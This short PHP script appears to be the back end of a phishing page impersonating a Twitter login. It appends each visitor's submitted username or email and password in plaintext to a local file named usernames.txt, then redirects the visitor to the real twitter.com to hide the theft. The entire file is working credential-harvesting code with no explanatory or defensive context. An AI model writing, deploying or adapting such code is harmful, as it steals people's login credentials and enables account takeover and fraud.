<?php

file_put_contents("usernames.txt", "Account: " . $_POST['usernameOrEmail'] . " Pass: " . $_POST['pass'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://twitter.com/');
exit();
